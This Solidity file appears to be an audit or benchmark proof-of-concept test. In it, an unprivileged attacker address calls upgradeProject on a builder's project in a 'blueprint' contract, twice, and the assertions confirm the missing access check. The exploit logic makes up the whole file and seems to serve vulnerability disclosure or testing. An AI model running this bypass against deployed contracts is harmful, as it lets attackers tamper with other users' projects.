// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_90_L01_r1 is ExhibitHarness {
    address internal builder = address(0xB0B);
    address internal attacker = address(0xBAD);

    function _createBuilderProject() internal returns (bytes32 pid) {
        pid = bytes32(uint256(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980));
        vm.prank(builder);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _victim(builder);

        bytes32 pid = _createBuilderProject();
        assertTrue(blueprint.getLatestProposalRequestID(builder) != bytes32(0), "proposal not created");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);

        // Unprivileged attacker resets the builder's project identifiers.
        bool ok = _bypass("unprivilegedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: attacker could not call upgradeProject");

        // Forbidden effect persists: attacker can keep mutating the project state.
        bool ok2 = _bypass("unprivilegedUpgradeProjectAgain", address(blueprint), data);
        assertTrue(ok2, "bypass failed on repeat");
    }
}
